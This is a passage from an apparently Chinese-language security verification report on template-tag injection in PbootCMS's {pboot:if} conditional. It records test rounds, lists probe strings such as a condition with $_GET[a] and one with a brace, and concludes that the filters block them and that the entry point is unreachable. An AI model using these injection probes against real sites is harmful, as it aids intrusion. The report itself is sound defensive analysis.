| opcache 缓存旧字节码，导致改文件不生效 | `php -m` 无 opcache 模块；`/opt/php74/etc/` 无 opcache 配置项 |
| PHP-FPM（www-data）无法写 /tmp，写日志静默失败 | `/tmp` 权限 `drwxrwxrwt`；`sudo -u www-data` 写入并读回 `ok` |

结论：**S9 确认**——`POST /index.php/home/Message/add` 下 `MessageController::add()` 未被调用。结合 S7（GET 花括号拦截）、S8（路由恒首页）、S10（模板缺占位），第 6 章三个阻断点全部有实测支撑。

适用范围限制：该结论只证明 `MessageController` 在当前路由下不可达，**不可外推**为所有控制器均不可达（`FormController` 的可达性已由 S11 判为未落库，但"未落库"与"未调用"仍是两件事）。

#### 9.5.9 第四轮（S5/S6 补验）与最终判定

原始输出：

```
CTRL  => YES
SUPER => {pboot:if($_GET[a])}YES{/pboot:if}
BRACE => {pboot:if(strlen("}")>0)}YES{/pboot:if}
PHPVER=7.4.33
```

判读：

| 用例 | 输出 | 结论 |
| - | - | - |
| `CTRL`（`{pboot:if(1==1)}YES{/pboot:if}`） | `YES` | 对照组成立，解析链路正常，排除"整条都不解析"的假阴性 |
| `SUPER`（条件含 `$_GET[a]`） | 原样返回 | 过滤二（超全局黑名单）生效，**S5 确认** |
| `BRACE`（条件含 `}`） | 原样返回 | 过滤三（`[^}]+`）生效，**S6 确认** |

最终台账：**13 项确认 / 1 项排除 / 0 项需补充验证 / 1 项疑似**。

对报告结论的净影响：

1. 第 4.1 节表格中"过滤二生效""过滤三生效"由代码推断升级为实测结论；第 4.3 节"编码绕过失败"的因果链因此完整（先被 Kernel 拦，绕过则被正则拦）。
2. 第 6 章入口不可达的结论不受影响——S5/S6 属条件求值层面的过滤，不涉及 payload 的投递链路。
3. 唯一未决项为 S14（版本影响范围），因缺 1.4.1 样本维持疑似。



